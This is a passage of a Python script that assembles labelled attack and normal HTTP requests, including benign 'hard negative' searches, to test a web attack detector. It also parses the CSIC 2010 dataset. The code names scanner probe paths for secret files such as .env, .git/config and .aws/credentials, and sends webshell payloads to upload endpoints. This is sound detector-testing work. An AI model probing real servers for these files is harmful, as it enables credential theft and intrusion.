    ("GET", "/search?q=how+to+write+a+script+tag", None, None),
    ("GET", "/search?q=what+is+SQL+injection", None, None),
    ("GET", "/search?q=database+design+notes", None, None),
    ("GET", "/search?q=path%2Fto%2Ffile", None, None),
    ("GET", "/search?q=100%25+cotton", None, None),
    ("GET", "/search?q=price+%3E+100", None, None),
    ("GET", "/search?q=x+%26+y", None, None),
    ("GET", "/products?page=2", None, None),
    ("GET", "/products?page=3&sort=price&order=asc", None, None),
    ("GET", "/api/items?limit=20&offset=0", None, None),
    ("GET", "/api/items?category=books&min=10&max=50", None, None),
    ("GET", "/api/items/42", None, None),
    ("GET", "/api/items/42/reviews", None, None),
    ("GET", "/api/health", None, None),
    ("GET", "/api/version", None, None),
    ("GET", "/api/users/me", None, None),
    ("GET", "/api/orders?status=shipped&from=2026-11-01", None, None),
    ("GET", "/css/style.css?v=3", None, None),
    ("GET", "/js/app.bundle.js?v=3", None, None),
    ("GET", "/images/logo.png", None, None),
    ("GET", "/images/product-1.jpg", None, None),
    ("GET", "/robots.txt", None, None),
    ("GET", "/sitemap.xml", None, None),
    ("GET", "/terms", None, None),
    ("GET", "/privacy", None, None),
    ("GET", "/contact", None, None),
    ("GET", "/about", None, None),
    ("HEAD", "/", None, None),
    ("OPTIONS", "/api/items", None, None),
    ("POST", "/login", "username=alice&password=correct-horse-battery-staple",
     "application/x-www-form-urlencoded"),
    ("POST", "/login", "username=bob&password=hunter2&remember=1",
     "application/x-www-form-urlencoded"),
    ("POST", "/api/login", '{"username":"carol","password":"s3cret-pass"}',
     "application/json"),
    ("POST", "/api/items", '{"name":"Notebook","price":12,"tags":["paper","office"]}',
     "application/json"),
    ("POST", "/api/items", '{"name":"Café latte","price":4.5,"currency":"EUR"}',
     "application/json"),
    ("POST", "/api/search", '{"query":"wireless headphones","page":1}',
     "application/json"),
    ("PUT", "/api/items/42", '{"name":"Notebook A5","price":13}',
     "application/json"),
    ("PATCH", "/api/items/42", '{"stock":50}', "application/json"),
    ("DELETE", "/api/items/99", None, None),
    ("POST", "/api/comments", '{"post":7,"text":"Great article, thanks!"}',
     "application/json"),
    ("POST", "/api/contact", '{"email":"user@example.com","message":"Hello"}',
     "application/json"),
    ("GET", "/search?q=%E3%81%93%E3%82%93%E3%81%AB%E3%81%A1%E3%81%AF", None, None),
    ("GET", "/search?q=hello+world&lang=en&page=2", None, None),
    ("GET", "/search?q=notebook&filters=price%3A10-50", None, None),
    ("GET", "/search?q=Rust+programming", None, None),
    ("GET", "/search?q=how+to+escape+quotes", None, None),
    ("GET", "/search?q=SQL+tutorial+for+beginners", None, None),
    ("GET", "/search?q=union+station+coffee", None, None),
    ("GET", "/search?q=1+or+2+player+game", None, None),
    ("GET", "/search?q=this+is+a+normal+query+with+spaces", None, None),
    ("GET", "/download/file/report-2026.pdf", None, None),
    ("GET", "/download/file/photo%20album.zip", None, None),
    ("GET", "/files/readme.txt", None, None),
]

# Additional benign search traffic.  The hard negatives matter: a security
# product that blocks a user searching for SQL documentation, a tennis club
# called "drop table", or the phrase "union select committee" is unusable.
NORMAL_SEARCH_TERMS = [
    "hello world",
    "weather in seoul",
    "SELECT committee notes",
    "union select committee",
    "union select notes",
    "select from calendar",
    "SELECT * FROM notes",
    "drop table tennis schedule",
    "drop table tennis club",
    "how to use AND OR",
    "what's up",
    "O'Reilly books",
    "C++ tutorial",
    "C# tutorial",
    "F# tutorial",
    "1=1 math",
    "1 OR 2",
    "1 or 2",
    "price 1 or 2",
    "score 1 = 1",
    "one plus one is two",
    "1 = 1 is true",
    "one equals one",
    "one or two",
    "x OR y",
    "true OR false",
    "Math: 1 = 1",
    "Math: 1 OR 2",
    "the answer is 1 or 2",
    "search 1 or 2",
    "filter a or b",
    "user@example.com",
    "2026-11-30",
    "안녕하세요 검색",
    "password reset",
    "login alice",
    "correct horse battery staple",
    "admin login help",
    "or",
    "and",
    "not",
    "SELECT",
    "union",
    "drop table",
    "search for a good coffee shop",
    "book title: the lord of the rings",
    "report -- final",
    "foo--bar",
    "price 1 > 0",
    "a = b",
    "a AND b",
    "what is SQL injection?",
    "best SQL tutorial",
    "database design notes",
    "order by price",
    "group by category",
    "select all items",
    "update profile",
    "delete my account",
    "insert coin",
    "John's file",
    "Alice O'Neil",
    "50% off",
    "a+b",
    "x_y",
    "email@example.com",
    "https://example.com/path?x=1",
    "한국어 검색어",
    "hello+world",
    "hello%20world",
    "project: alpha; status ok",
    "time 12:30:45",
    "phone 010-1234-5678",
    "path/to/file",
    "file name with spaces.pdf",
    "the quick brown fox",
    "how to escape quotes in a string",
    "what does -- mean in SQL",
    "difference between union and union all",
    "how to drop a table safely",
    "select a random row",
    "order by date descending",
    "filter by category and price",
    "<script> tag tutorial",
    "javascript array map example",
    "how to prevent cross site scripting",
    "what is a CRLF line ending",
    "path traversal explained",
    "SSRF protection guide",
    "XML external entity definition",
    "template engine syntax",
    "LDAP filter syntax",
    "MongoDB query operators",
    "deserialization best practices",
    "what is a webshell",
    "log4j security update",
    "shellshock patch notes",
    "open redirect prevention",
    "how to encode a URL",
    "percent encoding reference",
    "base64 encode a string",
    "regex for email validation",
    "JSON with quotes",
    "newline in a query string",
    "semicolon in a search term",
    "pipe character in text",
    "ampersand in a company name",
    "parentheses in a title",
    "brackets in a filename",
    "apostrophe in a name",
    "double quote in a phrase",
    "backslash in a Windows path",
    "dot dot in a relative path",
    "localhost development server",
    "127.0.0.1 test page",
    "how to configure nginx",
    "docker compose example",
    "kubernetes pod logs",
    "aws s3 bucket policy",
    "github actions workflow",
    "rust ownership tutorial",
    "python list comprehension",
    "typescript generics",
    "sql join examples",
    "linux command cheat sheet",
    "windows powershell help",
    "mac terminal shortcuts",
    "how to read a stack trace",
    "error 404 troubleshooting",
    "rate limit best practices",
    "cookie sameSite settings",
    "CORS preflight request",
    "JWT expiration time",
    "OAuth redirect URI",
    "CSRF token example",
    "content security policy",
    "input validation techniques",
    "output encoding rules",
    "prepared statements explained",
    "parameterized queries",
    "ORM query builder",
    "database migration guide",
    "backup and restore",
    "log rotation setup",
    "monitoring dashboards",
    "incident response plan",
    "vulnerability disclosure policy",
    "security headers checklist",
]


def stable_split(identifier: str) -> str:
    digest = hashlib.sha256(("split:" + identifier).encode()).digest()
    return "train" if digest[0] % 10 < 7 else "heldout"


def build_modern() -> list[dict]:
    requests: list[dict] = []
    for category, payloads in PAYLOADS.items():
        for index, payload in enumerate(payloads):
            identifier = f"modern:{category}:{index}"
            placement = index % 4
            method = "GET"
            path = SEARCH_PATHS[index % len(SEARCH_PATHS)]
            query = None
            body = None
            content_type = None
            headers: dict[str, str] = {}

            if category in HEADER_ATTACKS and index % 5 == 0:
                header = HEADER_ATTACKS[category][index % len(HEADER_ATTACKS[category])]
                headers[header] = payload
                path = "/search"
                query = "q=normal+search"
            elif category in BODY_CATEGORIES and placement >= 2:
                method = "POST"
                path = UPLOAD_PATHS[index % len(UPLOAD_PATHS)] if category == "webshell" else LOGIN_PATHS[index % len(LOGIN_PATHS)]
                if category == "xxe":
                    body = payload
                    content_type = "application/xml"
                elif category == "nosql" and payload.startswith("{"):
                    body = payload
                    content_type = "application/json"
                elif category == "deserialization" and payload.startswith('{"'):
                    body = payload
                    content_type = "application/json"
                else:
                    body = "input=" + urllib.parse.quote_plus(payload)
                    content_type = "application/x-www-form-urlencoded"
            elif category in {"traversal", "scanner", "webshell"}:
                if category == "scanner":
                    headers["User-Agent"] = payload
                    path = [".env", ".git/config", "wp-admin/", "phpmyadmin/", "actuator/env",
                            "server-status", "backup.sql", "config.php.bak", "web.config",
                            ".aws/credentials"][index % 10]
                    query = None
                elif category == "webshell":
                    method = "POST"
                    body = payload
                    content_type = "application/x-php"
                    path = UPLOAD_PATHS[index % len(UPLOAD_PATHS)]
                else:
                    path = "/files/" + urllib.parse.quote(payload, safe="/")
                    query = None
            elif category == "ssrf":
                query = "url=" + urllib.parse.quote(payload, safe="")
            elif category == "openredirect":
                query = "next=" + urllib.parse.quote(payload, safe="")
            elif category == "crlf":
                query = "q=" + urllib.parse.quote(payload, safe="")
            elif category == "ldap":
                query = "username=" + urllib.parse.quote(payload, safe="")
            elif category == "log4shell":
                headers["User-Agent"] = payload
                query = "q=normal+search"
            elif category == "shellshock":
                headers["User-Agent"] = payload
                query = "q=normal+search"
            else:
                query = "q=" + urllib.parse.quote(payload, safe="")

            if not headers.get("User-Agent"):
                headers["User-Agent"] = BROWSER_UAS[index % len(BROWSER_UAS)]
            headers["Accept"] = "*/*"

            requests.append(
                {
                    "id": identifier,
                    "source": "modern",
                    "category": category,
                    "label": "attack",
                    "split": stable_split(identifier),
                    "method": method,
                    "path": path,
                    "query": query,
                    "headers": headers,
                    "body": body,
                    "content_type": content_type,
                }
            )

    for index, (method, path, body, content_type) in enumerate(NORMAL_REQUESTS):
        identifier = f"normal:{index}"
        headers = {
            "User-Agent": BROWSER_UAS[index % len(BROWSER_UAS)],
            "Accept": "text/html,application/json;q=0.9,*/*;q=0.8",
        }
        if path.startswith("/api/"):
            headers["Accept"] = "application/json"
        requests.append(
            {
                "id": identifier,
                "source": "modern",
                "category": "normal",
                "label": "normal",
                "split": stable_split(identifier),
                "method": method,
                "path": path,
                "query": None,
                "headers": headers,
                "body": body,
                "content_type": content_type,
            }
        )

    for index, term in enumerate(NORMAL_SEARCH_TERMS):
        identifier = f"normal-search:{index}"
        encoder = urllib.parse.quote if index % 2 == 0 else urllib.parse.quote_plus
        path = SEARCH_PATHS[index % len(SEARCH_PATHS)]
        requests.append(
            {
                "id": identifier,
                "source": "modern",
                "category": "normal",
                "label": "normal",
                "split": stable_split(identifier),
                "method": "GET",
                "path": path,
                "query": "q=" + encoder(term, safe=""),
                "headers": {
                    "User-Agent": BROWSER_UAS[index % len(BROWSER_UAS)],
                    "Accept": "text/html,application/json;q=0.9,*/*;q=0.8",
                },
                "body": None,
                "content_type": None,
            }
        )
    return requests


# ---------------------------------------------------------------------------
# CSIC 2010 parser.  Every request is a raw HTTP message.  The dataset is
# independent of this repository (see README for the citation).
# ---------------------------------------------------------------------------


def parse_csic(path: Path, label: str, limit: int | None) -> list[dict]:
    """Parse raw HTTP messages until EOF, honouring Content-Length bodies.

    CSIC separates requests with a blank line, but a body can itself contain
    blank lines.  Splitting the file on blank lines therefore corrupts POSTs;
    walking the message stream by header terminator and body length does not.
    """
    data = path.read_text(encoding="utf-8", errors="replace")
    requests: list[dict] = []
    position = 0
    length = len(data)
    while position < length:
        while position < length and data[position] in "\r\n":
            position += 1
        if position >= length:
            break
        header_end = data.find("\n\n", position)
        separator = 2
        if header_end == -1:
            break
        # Tolerate CRLF messages: the blank line is preceded by \r.
        if header_end > position and data[header_end - 1] == "\r":
            header_end -= 1
            separator = 4
        head = data[position:header_end]
        lines = head.splitlines()
        if not lines or not re.match(
            r"^(GET|POST|PUT|DELETE|HEAD|OPTIONS|PATCH|TRACE) ", lines[0]
        ):
            position = header_end + separator
            continue
        try:
            method, target, _version = lines[0].split(" ", 2)
        except ValueError:
            position = header_end + separator
            continue
        headers: dict[str, str] = {}
        content_length = 0
        for line in lines[1:]:
            if ":" not in line:
                continue
            name, value = line.split(":", 1)
            name = name.strip()
            value = value.strip()
            if name.lower() == "content-length":
                try:
                    content_length = max(0, int(value))
                except ValueError:
                    content_length = 0
            headers[name] = value
        body_start = header_end + separator
        body = data[body_start : body_start + content_length]
        position = body_start + content_length
        parsed = urllib.parse.urlsplit(target)
        if parsed.scheme and parsed.netloc:
            path_value = parsed.path or "/"
            query = parsed.query or None
        else:
            path_value, _, query = target.partition("?")
            query = query or None
        identifier = f"csic:{label}:{len(requests)}"
        if limit is not None and len(requests) < 200000:
            pass
        requests.append(
            {
                "id": identifier,
                "source": "csic",
                "category": "csic_" + label,
                "label": label,
                "split": stable_split(identifier),
                "method": method,
                "path": path_value,
                "query": query,
                "headers": headers,
                "body": body[:65536] if body else None,
                "content_type": headers.get("Content-Type"),
            }
        )
    if limit and len(requests) > limit:
        # Keep an even sample across the whole capture instead of only the
        # first N requests, which would bias towards one session shape.
        stride = len(requests) / limit
        requests = [requests[int(index * stride)] for index in range(limit)]
        for index, request in enumerate(requests):
            request["id"] = f"csic:{label}:sample:{index}"
            request["split"] = stable_split(request["id"])
    return requests


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--out", default="tests/corpus/corpus.json")
    parser.add_argument("--csic-anomalous")
    parser.add_argument("--csic-normal")
    parser.add_argument("--csic-limit", type=int, default=3000,
                        help="maximum requests per CSIC file (default 3000)")
    args = parser.parse_args()

    corpus = build_modern()
    if args.csic_anomalous:
        corpus += parse_csic(Path(args.csic_anomalous), "attack", args.csic_limit)
    if args.csic_normal:
        corpus += parse_csic(Path(args.csic_normal), "normal", args.csic_limit)

    out = Path(args.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(json.dumps(corpus, ensure_ascii=False, indent=1) + "\n", encoding="utf-8")

    attacks = [item for item in corpus if item["label"] == "attack"]
    normals = [item for item in corpus if item["label"] == "normal"]
    heldout_attacks = [item for item in attacks if item["split"] == "heldout"]
    heldout_normals = [item for item in normals if item["split"] == "heldout"]
    print(f"corpus      {out} ({out.stat().st_size} bytes)")
    print(f"requests    {len(corpus)}: {len(attacks)} attack / {len(normals)} normal")
    print(f"held out    {len(heldout_attacks)} attack / {len(heldout_normals)} normal")
    by_category: dict[str, int] = {}
    for item in attacks:
        by_category[item["category"]] = by_category.get(item["category"], 0) + 1
    print("categories  " + ", ".join(f"{key}={value}" for key, value in sorted(by_category.items())))


if __name__ == "__main__":
    main()
